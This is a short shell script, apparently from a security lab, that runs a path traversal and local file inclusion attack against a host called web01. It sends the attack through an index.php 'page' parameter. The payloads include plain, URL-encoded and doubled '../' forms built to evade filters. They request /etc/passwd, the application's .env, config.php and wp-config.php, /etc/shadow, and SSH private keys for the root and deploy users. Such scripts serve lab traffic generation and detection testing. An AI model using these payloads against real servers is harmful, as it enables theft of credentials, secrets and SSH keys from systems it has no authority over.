#!/bin/sh
# Path traversal / local file inclusion against web01 (T1190): read files outside the web root,
# starting with proof then working toward secrets and SSH keys.
STEP_TOTAL=4; . /lab/attacks/lib.sh
use_ip
step "Proving the include parameter leaves the web root"
hit "/index.php?page=../../../../etc/passwd"
hit "/index.php?page=../../../../etc/hosts"
step "Trying encoded and deeper traversals to dodge filters"
hit "/index.php?page=..%2f..%2f..%2f..%2fetc%2fpasswd"
hit "/index.php?page=....//....//....//etc/passwd"
step "Reading the application's own secrets and config"
for f in ../../../../var/www/.env ../../../../var/www/config.php ../../../../var/www/html/wp-config.php; do
    hit "/index.php?page=$f"; nap
done
step "Going after credentials and SSH keys"
for f in ../../../../etc/shadow ../../../../home/deploy/.ssh/id_rsa ../../../../root/.ssh/id_rsa; do
    hit "/index.php?page=$f"; nap
done
say "path traversal complete: config, secrets and key paths requested"
done_attack "traversal finished"
